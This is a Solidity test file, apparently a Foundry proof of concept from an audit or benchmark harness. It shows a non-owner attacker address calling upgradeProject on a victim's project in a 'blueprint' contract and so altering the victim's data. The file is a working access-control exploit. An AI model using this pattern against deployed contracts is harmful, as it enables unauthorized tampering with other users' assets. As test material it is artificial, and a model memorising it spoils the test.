// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_426_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        bytes32 pid = keccak256("victimProject");

        // Victim creates a project with a proposal request (normal setup)
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");

        // Attacker is any non-owner address
        address attacker = address(0xA11CE1);
        _attacker(attacker);

        // Attacker calls upgradeProject on the victim's project
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: attacker can directly call upgradeProject again,
        // persistently mutating the victim's project data.
        vm.prank(attacker);
        blueprint.upgradeProject(pid);
    }
}
